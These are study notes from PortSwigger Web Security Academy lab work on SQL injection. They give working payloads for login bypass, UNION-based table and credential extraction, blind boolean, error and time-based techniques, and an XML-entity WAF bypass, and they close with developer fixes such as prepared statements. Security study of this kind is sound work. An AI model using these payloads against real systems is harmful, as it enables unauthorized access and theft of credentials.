# PortSwigger — SQL Injection Study Notes

> Transitioning from 10 years of IT development at a foreign bank → Application Security (AppSec)
> Tool: Burp Suite Community Edition
> Topic: **SQL Injection**

---

## Table of Contents

1. [SQLi Overview & Types](#1-sqli-overview--types)
2. [Basics — WHERE Clause / Login Bypass](#2-basics--where-clause--login-bypass)
3. [UNION-based Attacks](#3-union-based-attacks)
4. [Blind SQLi](#4-blind-sqli)
5. [Error-based SQLi](#5-error-based-sqli)
6. [Filter Bypass (WAF Bypass)](#6-filter-bypass-waf-bypass)
7. [DB-specific Syntax Differences](#7-db-specific-syntax-differences)
8. [Concept Highlights](#8-concept-highlights)
9. [Developer Takeaways](#9-developer-takeaways)

---

## 1. SQLi Overview & Types

SQL injection occurs when user input is **concatenated directly into a SQL query string**, causing the input to be interpreted as part of the query syntax. Types differ by how data is extracted.

| Type | How data is obtained | Difficulty |
|---|---|---|
| In-band (UNION) | Results shown **directly on screen** | ★ |
| Error-based | Data leaked in **error messages** | ★★ |
| Blind - Boolean | **Response differences** based on true/false | ★★★ |
| Blind - Error | **Error occurrence** based on true/false | ★★★ |
| Blind - Time | **Response time differences** based on true/false | ★★★ |
| Blind - OOB | Signal/data via **external channel (DNS/HTTP)** | ★★★★ (needs Collaborator) |

---

## 2. Basics — WHERE Clause / Login Bypass

### WHERE clause injection
Original query:
```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```
Payload `' OR 1=1--`:
```sql
... WHERE category = 'Gifts' OR 1=1--' AND released = 1
```
- `'` → close the string
- `OR 1=1` → always true → returns all rows
- `--` → comment out the rest (`AND released=1`) → unreleased products exposed

> If it's a GET parameter, you can edit it directly in the URL bar. For POST/cookie/header, Burp (Repeater) is needed.

### Login bypass
Original query:
```sql
SELECT * FROM users WHERE username = 'input' AND password = 'input'
```
username = `administrator'--`:
```sql
... WHERE username = 'administrator'--' AND password = '...'
```
- `'` closes the string, `--` comments out the entire password condition
- Log in as administrator without a password

---

## 3. UNION-based Attacks

UNION combines two query results. Requires **equal column counts** on both sides.

### 3.1 Determine number of columns
```sql
' ORDER BY 1--   (ok)
' ORDER BY 2--   (ok)
' ORDER BY 3--   (error) → 2 columns
```
or:
```sql
' UNION SELECT NULL--            (error)
' UNION SELECT NULL,NULL--       (ok) → 2 columns
```
> NULL is compatible with all types, ideal for counting only.

### 3.2 Find text column
```sql
' UNION SELECT 'abc',NULL--   (ok if column 1 is text)
' UNION SELECT NULL,'abc'--   (ok if column 2 is text)
```

### 3.3 Retrieve DB version
```sql
-- MySQL/MSSQL
' UNION SELECT @@version,NULL--
-- Oracle
' UNION SELECT BANNER,NULL FROM v$version--
```

### 3.4 List DB contents (stepwise enumeration)
```
Step 1: table list   → information_schema.tables (Oracle: all_tables)
Step 2: column list  → information_schema.columns (Oracle: all_tab_columns)
Step 3: extract data → SELECT username,password FROM table
```
```sql
-- non-Oracle
' UNION SELECT table_name,NULL FROM information_schema.tables--
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users_xxxx'--
' UNION SELECT username_xxx,password_xxx FROM users_xxxx--
```
> Table/column names are randomized, so the key is **feeding each result into the next query**.

---

## 4. Blind SQLi

When results aren't visible, infer data character-by-character via **true/false signals**.

### 4.1 Conditional responses
Inject into the `TrackingId` cookie:
```sql
' AND '1'='1   → "Welcome back" appears (true)
' AND '1'='2   → does not appear (false)
```
Data extraction:
```sql
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a
```
- Test each position × each character via Intruder **Cluster bomb**
- The combo where `Welcome back` appears is correct → detect with **Grep-Match**

### 4.2 Conditional errors
When there's no signal at all, **deliberately trigger an error** to distinguish true/false.
```sql
' || (SELECT CASE WHEN (condition) THEN TO_CHAR(1/0) ELSE '' END FROM dual) || '
```
- Condition true → `1/0` (divide by zero) → **error**
- Condition false → empty string → normal
- `WHERE username='administrator'` → error if the row exists
- The row with **HTTP 500** in Intruder results is correct

### 4.3 Time delays
When response & error signals are both blocked, use **time** as the signal.
```sql
'||(SELECT CASE WHEN (condition) THEN pg_sleep(10) ELSE pg_sleep(0) END)--
```
- True → 10s delay / False → immediate response
- 10s is a clear signal distinguishable from network jitter (PoC)

Stacked query version (add a new query with `;`):
```
x'%3BSELECT+CASE+WHEN+(1=1)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END--
```
- `%3B` = URL-encoded `;` (in cookies `;` is a delimiter, so encoding prevents truncation)

### 4.4 Out-of-band (OOB) — conceptual
- **interaction**: trigger a DNS request to confirm "it executed"
- **exfiltration**: embed data in the DNS subdomain to leak it
```
secret123.<Collaborator-domain>  ← password in the subdomain
```
> Requires **Burp Collaborator (Pro only)** → hard to practice on Community; understand the concept only.

---

## 5. Error-based SQLi

When verbose error messages are exposed, extract data via **type conversion errors**.
```sql
' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--
```
- `CAST('administrator' AS int)` → can't convert text to int → error
- Error message: `invalid input syntax for type integer: "administrator"` → **value exposed as-is**
- `1=` is just to satisfy the boolean syntax after `AND`
- **Much faster** than Blind (whole value at once, not char-by-char)

---

## 6. Filter Bypass (WAF Bypass)

### XML entity encoding bypass
When the request is XML and a WAF blocks `UNION`/`SELECT`:
```xml
<storeId><@hex_entities>1 UNION SELECT username||'~'||password FROM users</@hex_entities></storeId>
```
- **WAF**: sees encoded `&#x53;...`, thinks "not SELECT" → passes
- **XML parser**: restores `&#x53;` to `S` → executes `SELECT` in the query
- Exploits the difference in interpretation

> Use the **Hackvertor** extension (free in BApp Store) with the `<@hex_entities>` tag.
> - `hex_entities`: `&#x53;` (hex XML entity)
> - `dec_entities`: `&#83;` (decimal)
> - Auto-encodes tag contents **just before sending** (original stays visible on screen)
> - URL encoding (`%53`) doesn't work — the XML parser can't restore it

---

## 7. DB-specific Syntax Differences

Payloads must **match the target DB**. No copy-paste.

| Item | MySQL | MSSQL | Oracle | PostgreSQL |
|---|---|---|---|---|
| Comment | `#` or `-- ` (space) | `--` | `--` | `--` |
| Version | `@@version` | `@@version` | `v$version` | `version()` |
| Dummy table | not needed | not needed | **`FROM dual` required** | not needed |
| Table list | `information_schema.tables` | `information_schema.tables` | `all_tables` | `information_schema.tables` |
| String concat | `CONCAT()` | `+` | `\|\|` | `\|\|` |
| Delay | `SLEEP(10)` | `WAITFOR DELAY '0:0:10'` | `dbms_pipe.receive_message` | `pg_sleep(10)` |

> **DB fingerprinting**: `(SELECT '')` errors but `(SELECT '' FROM dual)` works → Oracle. Identify the DB type first via syntax reactions.

---

## 8. Concept Highlights

### 🔹 Role of the comment (`--`)
Neutralizes the leftover query after the injection (closing quote, `AND` conditions, etc.). The basic pattern is closing the string with `'` and cutting off the rest with `--`.

### 🔹 Quote parity
- 1 quote `'` → unbalanced (odd) → error
- 2 quotes `''` → balanced (even) → normal
- This difference confirms "input is entering the query = injection possible."

### 🔹 CASE WHEN + 1/0
A switch that **deliberately triggers an error (divide by zero) only when the condition is true**. True=error, false=normal. It's counter-intuitive because **the code run on true is the error code**.

### 🔹 When CASE executes
`SELECT ... FROM users WHERE ...` runs CASE only if a **row is returned**. With 0 rows, CASE never runs → used to test "existence."

### 🔹 CAST and type errors
On failing to convert text to int, the error message **exposes the value being converted**. Used as a data leak channel.

### 🔹 Stacked query (`;`)
`;` executes a **completely new query**. Not just `SELECT` but `DELETE`/`DROP` too, hence especially dangerous. In cookies `;` is a delimiter, so encode as `%3B`.

### 🔹 Out-of-band (OOB / OAST)
When response/error/time signals are all blocked, make the server **send a signal (DNS/HTTP) externally** to confirm/exfiltrate. DNS passes firewalls easily.

### 🔹 Parser differential
The gap where a WAF and an XML parser **interpret the same input differently**. Entity encoding is the classic example.

---

## 9. Developer Takeaways

| Vulnerability | Secure implementation |
|---|---|
| Concatenating input into query strings | **Prepared Statements (parameter binding)** — separate input from query structure |
| Raw queries in an ORM | Use parameter-binding APIs (JPA `?`, named parameters) |
| Exposing verbose error messages | Show users a **generic message**; keep details in server logs only |
| Relying only on WAF keyword filters | Blacklists are bypassable → **the real fix is Prepared Statements** |
| Excessive DB account privileges | **Least privilege** (restrict information_schema access, DDL) |
| Allowing stacked queries | Disable multi-statement execution |

> **Core principle**: the root cause of every SQLi type is "input becoming part of the query code." Prepared Statements break this coupling and defend regardless of type.

---

## SQLi Progress

- [x] WHERE clause (retrieve hidden data)
- [x] Login bypass
- [x] UNION — number of columns
- [x] UNION — column containing text
- [x] UNION — retrieving data from other tables
- [x] UNION — database version (Oracle / MySQL / MSSQL)
- [x] UNION — listing database contents (non-Oracle / Oracle)
- [x] Blind — conditional responses
- [x] Blind — conditional errors
- [x] Visible error-based
- [x] Blind — time delays
- [x] Blind — time delays + info retrieval
- [x] SQLi with filter bypass via XML encoding
- [ ] Blind — OOB interaction (conceptual, needs Collaborator)
- [ ] Blind — OOB data exfiltration (conceptual, needs Collaborator)

**Next topics**: Path traversal → OS command injection → SSRF → XSS → XXE → JWT

---

> ⚠️ All techniques in these notes were used only in the **authorized lab environment** of PortSwigger Web Security Academy.
> Testing other systems without authorization is illegal.
